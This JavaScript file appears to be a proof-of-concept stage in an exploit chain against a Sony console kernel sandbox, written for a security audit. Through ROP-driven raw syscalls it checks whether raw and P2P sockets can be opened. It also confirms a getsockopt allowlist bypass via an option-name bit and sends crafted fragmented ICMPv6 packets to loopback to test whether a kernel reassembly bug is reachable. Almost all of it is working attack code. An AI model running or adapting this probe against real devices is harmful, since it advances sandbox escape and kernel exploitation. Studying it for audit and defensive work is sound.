// NET REACH probe (2026-12-05 audit wave, 14.22 IDA): decides the sandbox reach of the new
// networking findings. NON-DESTRUCTIVE: socket creation, harmless getsockopt, and one ordinary
// (non-atomic) fragmented ICMPv6 echo over ::1 — the normal reassembly path, NOT the NI1 trigger.
//
//   N3  priv_check_cred grants raw-socket priv to non-jailed creds -> raw AF_INET6/AF_INET open?
//   P2P AF_INET type 10 (P2P TCP) / type 6 (P2P UDP) open with no cap; AF_INET6 type 6 -> EPROTOTYPE(41)
//   N5  optname |= 0x800000 skips the Sony sockopt allowlist: TCP_FUNCTION_BLK(0x2000) getsockopt
//       plain vs with the bit (plain ENOPROTOOPT(42) + bit OK => bypass confirmed)
//   NI1-pre  raw IPPROTO_FRAGMENT(44) socket sends two fragments of an ICMPv6 echo request to ::1;
//       an echo reply read back on the raw ICMPv6 socket proves loopback IPv6 input + frag6
//       reassembly are fed by a sandbox raw socket (NI1's reach). A plain echo is the control.
//
// errno per test via the in-ROP UDP-loopback carrier (errno_fn -> sendto(&errno) -> recvfrom).
// Beacons: NETR.

const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const SYS_GETSOCKOPT = 0x76;
const SYS_NANOSLEEP = 0xf0;
const NR_PORT = 0x303a;
const NR_SOCK_RAW = 3;
const NR_MSG_DONTWAIT = 0x80;
const NR_IPPROTO_FRAGMENT = 44;
const NR_IPPROTO_ICMPV6 = 58;

function nr_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function nr_errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '9': 'EBADF', '13': 'EACCES', '22': 'EINVAL', '35': 'EAGAIN', '41': 'EPROTOTYPE', '42': 'ENOPROTOOPT', '43': 'EPROTONOSUPPORT', '47': 'EAFNOSUPPORT', '78': 'ENOSYS' };
  return m['' + n] || `errno=${n}`;
}

// ICMPv6 checksum over the IPv6 pseudo-header (src = dst = ::1).
function nr_icmp6_cksum(msg) {
  let sum = 0;
  const addw = (w) => { sum += w; };
  addw(1); addw(1); // ::1 src and dst: only the last 16-bit word is non-zero
  addw((msg.length >>> 16) & 0xffff); addw(msg.length & 0xffff);
  addw(NR_IPPROTO_ICMPV6);
  for (let i = 0; i < msg.length; i += 2) addw((msg[i] << 8) | (i + 1 < msg.length ? msg[i + 1] : 0));
  while (sum > 0xffff) sum = (sum & 0xffff) + (sum >>> 16);
  return (~sum) & 0xffff;
}

function nr_echo(ident, seq, paylen) {
  const msg = new Array(8 + paylen).fill(0);
  msg[0] = 128; // echo request
  msg[4] = ident >> 8; msg[5] = ident & 0xff;
  msg[6] = seq >> 8; msg[7] = seq & 0xff;
  for (let i = 0; i < paylen; i++) msg[8 + i] = 0x41 + (i % 26);
  return msg;
}

function nr_put(bytes) {
  const p = malloc(bytes.length);
  for (let i = 0; i < bytes.length; i++) write8(p + i, bytes[i]);
  return p;
}

let nr = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const calls = [];
  const tests = [];
  let slot = 1; // slot 0 = boot getpid
  const push = (c) => { calls.push(c); return slot++; };

  // errno carrier: UDP 127.0.0.1:NR_PORT bound to itself
  const sa = malloc(16);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (NR_PORT >> 8) & 0xff); write8(sa + 3, NR_PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const csock = nr_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  csock.socket = true;
  push(csock);
  const cbind = nr_syscall(SYS_BIND, [0, sa, 16]); cbind.fd = true;
  push(cbind);

  // one test = call + errno capture (4 entries)
  const test = (name, call) => {
    const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);
    const cs = push(call);
    const errcall = { address: native_context.targets.errno_fn, args: [] };
    const send = nr_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); send.fd = true;
    errcall.forward = [{ to: send, arg: 1 }];
    push(errcall); push(send);
    const rs = push(nr_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]));
    calls[calls.length - 1].fd = true;
    tests.push({ name, cs, rs, scratch_off: scratch - backing });
    return call;
  };

  // --- N3 / P2P reach: plain socket() calls
  test('raw6_p0', nr_syscall(SYS_SOCKET, [AF_INET6, NR_SOCK_RAW, 0]));
  const icmp = test('raw6_icmp6', nr_syscall(SYS_SOCKET, [AF_INET6, NR_SOCK_RAW, NR_IPPROTO_ICMPV6]));
  const frag = test('raw6_frag', nr_syscall(SYS_SOCKET, [AF_INET6, NR_SOCK_RAW, NR_IPPROTO_FRAGMENT]));
  test('raw4_igmp', nr_syscall(SYS_SOCKET, [AF_INET, NR_SOCK_RAW, 2]));
  test('raw4_raw', nr_syscall(SYS_SOCKET, [AF_INET, NR_SOCK_RAW, 255]));
  test('p2p_tcp_t10', nr_syscall(SYS_SOCKET, [AF_INET, 10, 0]));
  test('p2p_udp_t6', nr_syscall(SYS_SOCKET, [AF_INET, 6, 0]));
  test('p2p6_t6_ctrl', nr_syscall(SYS_SOCKET, [AF_INET6, 6, 0]));

  // --- N5: TCP_FUNCTION_BLK getsockopt, plain vs allowlist-bypass bit
  const tcp = test('tcp_sock', nr_syscall(SYS_SOCKET, [AF_INET, SOCK_STREAM, 0]));
  const gbuf1 = malloc(64); const glen1 = malloc(8); write32(glen1, 64);
  const gbuf2 = malloc(64); const glen2 = malloc(8); write32(glen2, 64);
  const g1 = test('gso_tfb_plain', nr_syscall(SYS_GETSOCKOPT, [0, 6, 0x2000, gbuf1, glen1]));
  const g2 = test('gso_tfb_bit', nr_syscall(SYS_GETSOCKOPT, [0, 6, 0x802000, gbuf2, glen2]));
  tcp.forward = [{ to: g1, arg: 0 }, { to: g2, arg: 0 }];

  // --- NI1 reach: ICMPv6 echo over ::1, plain (control) and as two ordinary fragments
  const sin6 = malloc(28);
  write8(sin6 + 0, 28); write8(sin6 + 1, AF_INET6); write8(sin6 + 23, 1); // ::1
  const plain = nr_echo(0x1111, 1, 24); // kernel fills the ICMPv6 checksum on raw ICMPv6 sockets
  const pmsg = nr_put(plain);
  const fmsg = nr_echo(0x2222, 2, 24); // 32 bytes total
  const ck = nr_icmp6_cksum(fmsg);
  fmsg[2] = ck >> 8; fmsg[3] = ck & 0xff;
  const fid = 0x5eed0001;
  const fraghdr = (offset8, more) => {
    const ol = (offset8 << 3) | (more ? 1 : 0);
    return [NR_IPPROTO_ICMPV6, 0, ol >> 8, ol & 0xff, (fid >>> 24) & 0xff, (fid >>> 16) & 0xff, (fid >>> 8) & 0xff, fid & 0xff];
  };
  const f1 = nr_put(fraghdr(0, true).concat(fmsg.slice(0, 16)));
  const f2 = nr_put(fraghdr(2, false).concat(fmsg.slice(16)));

  const sendPlain = test('echo_plain_send', nr_syscall(SYS_SENDTO, [0, pmsg, plain.length, 0, sin6, 28]));
  const sendF1 = test('frag1_send', nr_syscall(SYS_SENDTO, [0, f1, 24, 0, sin6, 28]));
  const sendF2 = test('frag2_send', nr_syscall(SYS_SENDTO, [0, f2, 24, 0, sin6, 28]));
  frag.forward = [{ to: sendF1, arg: 0 }, { to: sendF2, arg: 0 }];

  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 100000000); // 100 ms for netisr
  push(nr_syscall(SYS_NANOSLEEP, [ts, 0]));

  const recvs = [];
  const icmpFwd = [{ to: sendPlain, arg: 0 }];
  for (let i = 0; i < 6; i++) {
    const rb = malloc(128);
    const rc = nr_syscall(SYS_RECVFROM, [0, rb, 128, NR_MSG_DONTWAIT, 0, 0]);
    icmpFwd.push({ to: rc, arg: 0 });
    recvs.push({ slot: push(rc), off: rb - backing });
  }
  icmp.forward = icmpFwd;

  nr = { tests, recvs, gbuf2_off: gbuf2 - backing, glen2_off: glen2 - backing };
  return calls;
}

function nr_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!nr) { beacon('NETR', 'state missing'); flush_beacons(); return; }
  const out = {};
  for (const t of nr.tests) {
    const ret = nr_res(t.cs);
    const rr = nr_res(t.rs);
    const e = stage_view.getUint32(t.scratch_off, true) >>> 0;
    const err = ret === -1 ? (rr === 4 ? nr_errname(e) : `NO-CAPTURE(recv=${rr})`) : '-';
    out[t.name] = { ret, err };
    beacon('NETR', `${t.name}: ret=${ret} errno=${err}`);
  }
  flush_beacons();
  beacon('NETR', `gso_bit out len=${stage_view.getUint32(nr.glen2_off, true)}`);
  const seen = [];
  for (const r of nr.recvs) {
    const n = nr_res(r.slot);
    if (n <= 0) { seen.push(`${n}`); continue; }
    const type = stage_view.getUint8(r.off);
    const ident = (stage_view.getUint8(r.off + 4) << 8) | stage_view.getUint8(r.off + 5);
    seen.push(`${n}:t${type}/id${ident.toString(16)}`);
  }
  beacon('NETR', `icmp6 recv: ${seen.join(' ')}`);
  const has = (t, id) => seen.some((s) => s.includes(`t${t}/id${id}`));
  const ok = (k) => out[k] && out[k].ret >= 0;
  beacon(
    'NETR',
    `VERDICT N3raw6=${ok('raw6_p0') || ok('raw6_icmp6') ? 'OPEN' : 'BLOCKED'} raw4=${ok('raw4_raw') || ok('raw4_igmp') ? 'OPEN' : 'BLOCKED'} ` +
      `P2P_tcp=${ok('p2p_tcp_t10') ? 'OPEN' : 'BLOCKED'} P2P_udp=${ok('p2p_udp_t6') ? 'OPEN' : 'BLOCKED'} ` +
      `N5=${!ok('gso_tfb_plain') && ok('gso_tfb_bit') ? 'BYPASS' : 'plain=' + out.gso_tfb_plain.err + '/bit=' + out.gso_tfb_bit.err} ` +
      `loop6_echo=${has(129, '1111') ? 'YES' : 'no'} frag_reassembly=${has(129, '2222') ? 'YES(NI1 reachable)' : 'no'}`,
  );
  flush_beacons();
}
